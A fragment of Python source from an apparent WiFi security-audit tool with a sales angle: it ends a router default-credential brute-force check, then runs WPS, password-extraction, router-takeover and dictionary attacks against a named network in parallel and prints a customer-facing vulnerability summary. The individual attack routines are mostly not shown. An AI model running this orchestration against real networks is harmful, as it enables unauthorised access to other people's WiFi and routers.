            except Exception as e:
                log(f"  [{username}/{password}] -> Error: {str(e)[:50]}")

        # STEP 3: Results
        log(f"\n{'='*50}")
        log("STEP 3: Attack Results")
        log(f"  Credentials tested: {len(credentials)}")
        log(f"  Result: Could not access router with default credentials")
        log(f"\n  This is GOOD - your router admin password is not using defaults.")
        log(f"  However, still verify:")
        log(f"    - Remote management is disabled")
        log(f"    - Firmware is up to date")
        log(f"    - No unknown port forwards exist")

        return self._fix_section("Router Takeover", [
            "Admin password appears secure (not using defaults)",
            "Still recommend: Change periodically (every 90 days)",
            "Disable remote administration (WAN access)",
            "Update router firmware to latest version",
            "Review port forwarding rules",
            "Enable login alerts if supported"
        ])

    def demo_all_attacks(self, network, all_networks, log):
        ssid = network.get('ssid', 'Unknown')
        log("="*60)
        log("     LIVE ATTACK DEMONSTRATION - ALL ATTACKS")
        log("="*60)
        log(f"\n  Target: {ssid}")
        log(f"  Date: {datetime.now().strftime('%Y-%m-%d %H:%M')}")
        log(f"  Mode: Parallel execution (WiFi attacks serialized)\n")

        import threading as _th

        results = {}

        def run_wps():
            results['wps'] = self.demo_wps_attack(network, log)

        def run_extract():
            results['extract'] = self.demo_extract_passwords(network, log)

        def run_router():
            results['router'] = self.demo_router_takeover(network, log)

        def run_dict():
            results['dict'] = self.demo_dictionary_attack(network, log)

        # Phase 1: Run WPS + Extract + Router in parallel (independent)
        log(f"\n{'#'*60}\n  PHASE 1: WPS + Extract + Router (parallel)\n{'#'*60}")
        t1 = _th.Thread(target=run_wps, daemon=True)
        t2 = _th.Thread(target=run_extract, daemon=True)
        t3 = _th.Thread(target=run_router, daemon=True)
        t1.start(); t2.start(); t3.start()
        t1.join(); t2.join(); t3.join()

        # Phase 2: Dictionary attack (needs WiFi, must be serialized)
        log(f"\n{'#'*60}\n  PHASE 2: Dictionary Attack (WiFi)\n{'#'*60}")
        run_dict()

        success_count = sum(1 for v in results.values() if 'ATTACK SUCCEEDED' in v)

        log(f"\n{'='*60}")
        log(f"\nDEMONSTRATION SUMMARY FOR CUSTOMER\n")
        log(f"  Network: {ssid}")
        log(f"  Attacks Demonstrated: 4 (3 parallel + 1 WiFi)")
        log(f"  Successful Attacks: {success_count}/4")
        if success_count > 0:
            log(f"\n  YOUR NETWORK HAS {success_count} VULNERABILITIES!")
            log(f"\n  WE CAN FIX THIS:")
            log(f"  Our security service will patch all vulnerabilities")
        else:
            log(f"\n  No immediate vulnerabilities found!")
            log(f"  We recommend regular audits and WPA3 upgrade.")
        return ""

    def _gen_strong_pw(self):
        chars = string.ascii_letters + string.digits + "!@#$%^&*"
        return ''.join(random.choice(chars) for _ in range(16))
